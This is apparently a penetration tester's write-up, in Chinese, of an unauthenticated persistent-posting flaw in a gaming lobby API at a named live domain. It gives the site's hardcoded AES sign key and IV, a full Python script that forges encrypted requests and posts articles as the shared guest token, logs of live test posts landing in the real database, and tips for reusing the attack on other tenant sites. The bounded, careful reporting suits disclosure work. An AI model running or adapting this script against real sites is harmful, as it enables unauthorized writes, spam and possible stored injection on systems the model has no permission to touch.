# /hall/api/message/publicityPlaza/user/postArticle 未授权持久化发帖

## 0. 面与原理
- 大厅前端（Cocos Creator + Vue3/Vite）每个 `/hall/api/**` 请求都带 `token` 头；游客态 token 是**前端内联的公开静态串**，全站访客共用。
- `/hall/api/message/publicityPlaza/*` 是"晒单/发现广场"内容面：`user/postArticle` 写入、`homePage` 分页读取。
- 写入侧只校验"token 头是否为一个已存在的游客态 token"，**不校验账号、不校验角色、不校验内容**；读出侧 `homePage` 对匿名全开放。
- 信封：body 只有 `{"encryptString": "<base64>"}`，明文 JSON 用 AES-128-CBC 加密。

## 1. 协议参数
```
IV      = 5421698523412578
body key= md5(token + md5(token))[2:18]          # 16 hex 字符 = 8 字节，按前端实现转 binary key
sign    = AES-128-CBC(serverTime + x-request-id, key="tgJt2ol!^E)E8(%P", iv=IV)
padding = ZeroPadding（不是 PKCS7）
```
请求头（缺一可能落到 13 字节 403 头级规则）：
```
Host: <api_domain>
token: <公开游客静态 token>
siteCode: 1366
currency: USDT
language: zh
platformType: 5
x-data-mode: json_cipher
x-version: <前端版本串>
x-request-id: <uuid>
sign: <上面算出的 base64>
Content-Type: application/json
```

## 2. 复现脚本（python3 + requests + pycryptodome）
```python
#!/usr/bin/env python3
# publicityPlaza_postArticle_probe.py
# 用法: python3 publicityPlaza_postArticle_probe.py
import base64, hashlib, json, time, uuid
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE       = "https://www.jxgj.one"
SITE_CODE  = "1366"
CURRENCY   = "USDT"
PLATFORM   = "5"
TOKEN      = "<公开游客静态 token；从前端首页 chunk 内联取，或见 kb jxyl2-vip-lobby-runtime-crypto-sitecode1366>"
IV         = b"5421698523412578"
SK         = "tgJt2ol!^E)E8(%P"          # sign key (AES-128-CBC)

def k1(token: str) -> bytes:
    h = hashlib.md5(token.encode()).hexdigest()
    return hashlib.md5((token + h).encode()).hexdigest()[2:18].encode()

def aes_enc(plain: bytes, key: bytes) -> str:
    c = AES.new(key, AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(pad(plain, 16))).decode()

def envelope(obj, token=TOKEN) -> dict:
    return {"encryptString": aes_enc(json.dumps(obj, separators=(",", ":")).encode(), k1(token))}

def headers(token=TOKEN) -> dict:
    ts   = str(int(time.time() * 1000))
    rid  = str(uuid.uuid4())
    sign = aes_enc((ts + rid).encode(), SK.encode())
    return {
        "Host": "www.jxgj.one",
        "token": token, "siteCode": SITE_CODE, "currency": CURRENCY,
        "language": "zh", "platformType": PLATFORM,
        "x-data-mode": "json_cipher",
        "x-version": "<前端版本串>", "x-request-id": rid,
        "sign": sign, "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0",
    }

def post(path, body, token=TOKEN):
    r = requests.post(BASE + path, headers=headers(token),
                      data=json.dumps(body), timeout=15, verify=False,
                      proxies={"http": None, "https": None})
    print(path, "->", r.status_code, r.text[:400])
    return r

def home_page(size=3):
    return post("/hall/api/message/publicityPlaza/homePage", envelope({"page": 1, "size": size}))

def post_article(content):
    return post("/hall/api/message/publicityPlaza/user/postArticle",
                envelope({"content": content, "fileType": 0,
                          "imgUrl": "", "videoUrl": "", "currency": CURRENCY}))

if __name__ == "__main__":
    home_page()                                        # ① 基线：articlesCount / publisherID
    mark = f"<b>probe-{int(time.time())}</b> plain"    # ② 写探针（无脚本、无外链）
    post_article(mark)
    home_page()                                        # ③ 读回：articlesCount+1, 首条 content==mark
    post_article("x")                                  # ④ 负控A：随机 token 应 410099
    # 负控A 需显式改 token：
    # post("/hall/api/message/publicityPlaza/user/postArticle",
    #      envelope({"content": "neg"}, token="zzz-rand-4778"), token="zzz-rand-4778")
    # ⑤ 负控B：空 DTO
    # post("/hall/api/message/publicityPlaza/user/postArticle", envelope({}))
```

## 3. 实测回显（2026-11-12，siteCode=1366）
```
① POST .../publicityPlaza/homePage  {"page":1,"size":3}
   200 {"code":1,"data":{"publisher":{"id":2460005,"account":"guest_****","articlesCount":58,...},"data":[...]}}
② POST .../publicityPlaza/user/postArticle
   {"content":"<b>zz4778probe-1794436568</b> plain-no-script","fileType":0,"imgUrl":"","videoUrl":"","currency":"USDT"}
   200 {"code":1,"msg":"返回成功","data":{"status":true,"msg":""}}
③ POST .../publicityPlaza/homePage
   200 articlesCount=59；首条 {"id":1680003,"useridx":357707409,"publisherID":2460005,
        "createTime":1794436571,"fileType":0,
        "content":"<b>zz4778probe-1794436568</b> plain-no-script"}
④ 负控A：随机 token → 200 {"code":-1,"err_code":410099,"msg":"当前设备已被登出..."}  未落库
⑤ 负控B：body = encryptString({}) → 200 {"code":1,"data":{"status":true}}；读回多出 content='' 的 id=1800001，articlesCount=60
```

## 4. 判据汇总
| 观察 | 结论 |
|---|---|
| 写 200 + `code=1` + `data.status=true` | 接口受理，但**不能单独作为未授权证据**（有的栈空参也回 success） |
| `articlesCount` 严格 +1 | 真落库（关键判据） |
| 读回首条 `content` 与探针串逐字节相同、`createTime` == 投递时刻、`publisherID` == 基线里的共享游客发布者 | 写入者身份即"公开游客静态 token"，非登录用户 |
| 随机 token → `err_code=410099` | 排除"任取 token 都成功"的假阳性 |
| `token` 头留空 → `code=999「解析包异常」` | 说明该写面要求"公开游客 token"，不是零 token 回落 guest |
| 空 DTO → `code=1` 且落一条 `content=''` | 无必填/长度校验（可用来批量刷空帖） |

## 5. 边界与未成立的部分（如实记录，别过度声称）
- **存储型 XSS 未确认**：服务端存 HTML 未编码已证（`<b>` 原样读出），但该租户 `publicityPlazaConfig.display=false`（前端"发现"入口关闭），且文章列表渲染 chunk 未落盘，无法确认前端用 `innerHTML` 渲染 → 只能定性为"存储型 output encoding 缺陷前置"。
- **跨用户读取未成立**：`homePage?size=100` 的 60 条 `useridx` 全为 357707409（同一共享游客发布者），站内该 feed 里没有其它真实用户内容可做差分。
- **`all` / `search` 接口恒空**：`data.data` 一律空数组，不能用它们做全量枚举；`read` 的真实 DTO 是 `{"ids":[...]}`，属"标记已读"写操作。
- **后台审核消费面无证据**：在 siteadmin 前端包（离线解包树）× 多份产物里 grep `publicityPlaza|postArticle|晒单|审核` 全 0 命中，不能声称"能投递到后台待审列表"。
- **删除/回滚接口未暴露**：探测时只用无脚本无外链的纯文本探针，避免长期污染目标公告板。

## 6. 平移提示
同栈白标大厅（多租户 siteCode）多为同一套 `/hall` 网关，`message/publicityPlaza/{homePage,user/postArticle}` 路由与 `json_cipher` 信封通用；换租户只需换 API 域名、`siteCode`、一个启用币种与对应前端内联的公开 token。若某租户 `code=999` 或 410099，优先怀疑 token 不是该租户的游客静态串（跨租户 token 不通用）。